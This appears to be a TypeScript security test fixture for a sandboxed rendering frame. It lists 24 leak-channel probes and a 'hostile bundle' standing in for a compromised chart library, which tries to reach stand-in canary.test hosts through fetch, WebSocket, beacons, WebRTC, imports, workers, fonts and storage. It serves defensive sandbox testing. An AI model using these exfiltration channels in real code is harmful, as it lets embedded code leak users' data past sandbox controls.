/** A leak probe: one try of one leak channel (security §2.1) from the Worker of a frame. */
interface LeakProbe {
  name: string;
  channel: string;
  /** True when the control run, with no frame CSP, must show the probe's canary name. */
  network: boolean;
}

export const LEAK_PROBES: LeakProbe[] = [
  { name: "lc1-fetch", channel: "LC1", network: true },
  { name: "lc1-xhr", channel: "LC1", network: true },
  { name: "lc1-websocket", channel: "LC1", network: true },
  { name: "lc1-eventsource", channel: "LC1", network: true },
  { name: "lc1-beacon", channel: "LC1", network: false },
  { name: "lc2-webrtc", channel: "LC2", network: false },
  { name: "lc3-navigate", channel: "LC3", network: false },
  { name: "lc4-open", channel: "LC4", network: false },
  { name: "lc5-prefetch", channel: "LC5", network: false },
  { name: "lc6-dns-prefetch", channel: "LC6", network: false },
  { name: "lc7-css", channel: "LC7", network: false },
  { name: "lc8-media", channel: "LC8", network: false },
  { name: "lc9-font", channel: "LC9", network: true },
  { name: "lc10-import-scripts", channel: "LC10", network: true },
  { name: "lc10-import", channel: "LC10", network: true },
  { name: "lc10-url-worker", channel: "LC10", network: false },
  { name: "lc11-nested-worker", channel: "LC11", network: true },
  { name: "lc12-ping", channel: "LC12", network: false },
  { name: "lc13-report", channel: "LC13", network: false },
  { name: "lc14-storage", channel: "LC14", network: false },
  { name: "lc14-broadcast", channel: "LC14", network: false },
  { name: "lc15-device", channel: "LC15", network: false },
  { name: "lc16-shared-memory", channel: "LC16", network: false },
  { name: "lc16-busy-loop", channel: "LC16", network: false },
];

/**
 * Hostile frame bundle: test code in place of a compromised Mermaid or Vega.
 * On a request, it runs each probe and replies with one outcome for each: sent, blocked or absent.
 */
export const HOSTILE_BUNDLE: string = String.raw`
const canary = (name) => "https://" + name + ".canary.test/x";
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const settle = (promise) => Promise.race([promise.then(() => "sent", () => "blocked"), wait(1500).then(() => "sent")]);
const attempt = async (run) => {
  try { return await run(); } catch { return "blocked"; }
};
const absentUnless = (present, run) => (present ? attempt(run) : Promise.resolve("absent"));
const probes = {
  "lc1-fetch": () => settle(fetch(canary("lc1-fetch"))),
  "lc1-xhr": () => attempt(() => { const request = new XMLHttpRequest(); request.open("GET", canary("lc1-xhr")); request.send(); return "sent"; }),
  "lc1-websocket": () => attempt(() => { new WebSocket("wss://lc1-websocket.canary.test/x"); return "sent"; }),
  "lc1-eventsource": () => absentUnless(typeof EventSource === "function", () => { new EventSource(canary("lc1-eventsource")); return "sent"; }),
  "lc1-beacon": () => absentUnless(typeof navigator.sendBeacon === "function", () => (navigator.sendBeacon(canary("lc1-beacon"), "x") ? "sent" : "blocked")),
  "lc2-webrtc": () => absentUnless(typeof RTCPeerConnection === "function", () => { const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:lc2-webrtc.canary.test:3478" }] }); peer.createDataChannel("x"); return peer.createOffer().then((offer) => peer.setLocalDescription(offer)).then(() => "sent"); }),
  "lc3-navigate": () => absentUnless(typeof document === "object", () => { location.href = canary("lc3-navigate"); return "sent"; }),
  "lc4-open": () => absentUnless(typeof open === "function", () => (open(canary("lc4-open")) ? "sent" : "blocked")),
  "lc5-prefetch": () => absentUnless(typeof document === "object", () => "sent"),
  "lc6-dns-prefetch": () => absentUnless(typeof document === "object", () => "sent"),
  "lc7-css": () => absentUnless(typeof document === "object", () => "sent"),
  "lc8-media": () => absentUnless(typeof Image === "function", () => "sent"),
  "lc9-font": () => absentUnless(typeof FontFace === "function", () => { const face = new FontFace("x", "url(" + canary("lc9-font") + ")"); self.fonts?.add(face); return settle(face.load()); }),
  "lc10-import-scripts": () => attempt(() => { importScripts(canary("lc10-import-scripts")); return "sent"; }),
  "lc10-import": () => settle(import(canary("lc10-import"))),
  "lc10-url-worker": () => attempt(() => { new Worker(canary("lc10-url-worker")); return "sent"; }),
  "lc11-nested-worker": () => attempt(() => {
    const source = "fetch('" + canary("lc11-nested-worker") + "').catch(() => {})";
    new Worker(URL.createObjectURL(new Blob([source], { type: "text/javascript" })));
    return wait(500).then(() => "sent");
  }),
  "lc12-ping": () => absentUnless(typeof document === "object", () => "sent"),
  "lc13-report": () => absentUnless(typeof ReportingObserver === "function", () => "sent"),
  "lc14-storage": () => attempt(async () => {
    const results = [];
    for (const run of [() => indexedDB.open("x"), () => caches.open("x")]) {
      try { await run(); results.push("sent"); } catch { results.push("blocked"); }
    }
    return results.includes("sent") ? "sent" : "blocked";
  }),
  "lc14-broadcast": () => absentUnless(typeof BroadcastChannel === "function", () => { new BroadcastChannel("tavola-canary").postMessage("leak"); return "sent"; }),
  "lc15-device": () => absentUnless(typeof Notification === "function" && typeof Notification.requestPermission === "function", () => settle(Notification.requestPermission())),
  "lc16-shared-memory": () => Promise.resolve(typeof SharedArrayBuffer === "function" ? "sent" : "absent"),
  "lc16-busy-loop": () => { const start = performance.now(); while (performance.now() - start < 1000) {} return Promise.resolve("sent"); },
};
onmessage = async (event) => {
  const outcomes = {};
  for (const [name, run] of Object.entries(probes)) outcomes[name] = await run();
  await wait(1500);
  postMessage({ id: event.data.id, reply: outcomes });
};
`;

/** Frame bundle for S-002: it echoes each request after a delay, and says that it runs in a Worker. */
export const ECHO_BUNDLE: string = String.raw`
onmessage = (event) => {
  setTimeout(() => postMessage({ id: event.data.id, reply: { echo: event.data.request, worker: typeof WorkerGlobalScope === "function" } }), 300);
};
`;
